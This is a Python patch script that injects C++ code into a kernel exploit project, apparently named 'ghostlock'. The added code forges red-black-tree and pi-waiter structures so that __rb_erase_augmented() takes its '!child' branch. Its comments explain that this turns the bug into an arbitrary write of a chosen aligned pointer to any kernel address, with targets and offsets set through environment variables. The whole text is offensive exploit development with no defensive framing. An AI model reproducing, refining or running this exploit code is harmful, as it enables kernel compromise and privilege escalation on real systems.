p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

start = s.find("            struct pselect_waiter_word words[] = {")
assert start > 0
end = s.find("};", start)
end += 2
old_block = s[start:end]

new_block = nl.join([
    "            /* GLK_ARM_CHILD selects the *other* rb_erase arm: with",
    "             * rb_right == 0 and rb_left == T != 0, __rb_erase_augmented()",
    "             * takes the \"!child\" branch, which stores pc into *T and then",
    "             * forces rebalance = NULL (rbtree_augmented.h:223-229) -- no",
    "             * __rb_erase_color(), and parent = pc & ~3 only needs to be a",
    "             * readable/writable window.  That makes T arbitrary and the",
    "             * stored value any 4-byte aligned pointer, so the three-zero",
    "             * neighbourhood constraint disappears: lock can stay inside our",
    "             * own payload page and the target can be any kernel address.",
    "             */",
    "            const bool arm_child = std::getenv(\"GLK_ARM_CHILD\") != nullptr;",
    "            const auto env_off = [](const char *name, uint64_t dflt) {",
    "                const char *v = std::getenv(name);",
    "                return (v != nullptr) ? static_cast<uint64_t>(std::strtoull(v, nullptr, 16))",
    "                                      : dflt;",
    "            };",
    "            const uint64_t child_target =",
    "                    clean_alias(env_off(\"GLK_TARGET_OFF\", 0x03b97708ULL));",
    "            const uint64_t child_parent =",
    "                    static_cast<uint64_t>(session::g_exploit_session.heap.current.base) +",
    "                    env_off(\"GLK_PARENT_OFF\", 0xE00ULL);",
    "            struct pselect_waiter_word words[] = {",
    "                {2, arm_child ? child_parent",
    "                              : clean ? 1ULL",
    "                                      : (session::g_exploit_session.heap.current.fake_right),",
    "                 \"tree_pc\"},",
    "                {3, arm_child ? 0ULL : (clean ? clean_value : 0ULL), \"tree_right\"},",
    "                {4, arm_child ? child_target : (clean ? 0ULL : request->target),",
    "                 \"tree_left\"},",
    "                {5, clean ? 0ULL",
    "                          : (session::g_exploit_session.heap.current.fake_right), \"pi_pc\"},",
    "                {6, 0, \"pi_right\"},",
    "                {7, clean ? 0ULL : request->target, \"pi_left\"},",
    "                {8, (session::g_exploit_session.heap.current.fake_task), \"task\"},",
    "                {9, arm_child",
    "                          ? static_cast<uint64_t>(",
    "                                    session::g_exploit_session.heap.current.fake_lock)",
    "                          : (clean ? clean_lock_final",
    "                                   : (session::g_exploit_session.heap.current.fake_lock)),",
    "                 \"lock\"},",
    "                {10, clean ? 0ULL",
    "                           : ((static_cast<uint64_t>(kernel::FAKE_WAITER_PRIO) << 32) | 3),",
    "                 \"wake_prio\"},",
    "                {11, clean ? 139ULL : 0ULL, \"deadline\"},",
    "                {12, 0, \"ww_ctx\"},",
    "            };",
])
s = s[:start] + new_block + s[end:]
open(p, 'w', encoding='utf-8', newline='').write(s)
print("GLK_ARM_CHILD added (arbitrary target + arbitrary aligned pointer value)")
